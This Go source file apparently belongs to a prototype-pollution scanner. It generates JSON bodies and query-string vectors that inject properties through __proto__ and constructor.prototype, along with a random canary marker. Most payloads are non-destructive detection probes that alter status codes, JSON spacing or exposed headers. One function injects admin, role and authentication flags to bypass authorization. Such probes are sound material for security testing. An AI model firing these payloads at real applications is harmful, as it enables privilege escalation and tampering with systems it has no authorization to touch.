package payload

import (
	"crypto/rand"
	"encoding/hex"
	"strconv"
)

func Canary() string {
	buffer := make([]byte, 4)
	if _, err := rand.Read(buffer); err != nil {
		return "taint0000"
	}
	return "taint" + hex.EncodeToString(buffer)
}

func ReflectBodies(property, value string) []string {
	return []string{
		`{"__proto__":{"` + property + `":"` + value + `"}}`,
		`{"constructor":{"prototype":{"` + property + `":"` + value + `"}}}`,
	}
}

func StatusBodies(code int) []string {
	status := strconv.Itoa(code)
	return []string{
		`{"__proto__":{"status":` + status + `}}`,
		`{"constructor":{"prototype":{"status":` + status + `}}}`,
	}
}

func SpacesBodies(width int) []string {
	spaces := strconv.Itoa(width)
	return []string{
		`{"__proto__":{"json spaces":` + spaces + `}}`,
		`{"constructor":{"prototype":{"json spaces":` + spaces + `}}}`,
	}
}

func ExposedHeaderBodies(canary string) []string {
	return []string{
		`{"__proto__":{"exposedHeaders":["` + canary + `"]}}`,
		`{"constructor":{"prototype":{"exposedHeaders":["` + canary + `"]}}}`,
	}
}

func HeadBodies() []string {
	return []string{
		`{"__proto__":{"head":true}}`,
		`{"constructor":{"prototype":{"head":true}}}`,
	}
}

func AuthBodies() []string {
	gates := `"admin":true,"isAdmin":true,"is_admin":true,"isAdministrator":true,"role":"admin","authenticated":true,"auth":true,"loggedIn":true`
	return []string{
		`{"__proto__":{` + gates + `}}`,
		`{"constructor":{"prototype":{` + gates + `}}}`,
	}
}

func QueryVectors(property, value string) []string {
	return []string{
		"__proto__[" + property + "]=" + value,
		"constructor[prototype][" + property + "]=" + value,
		"__proto__." + property + "=" + value,
	}
}
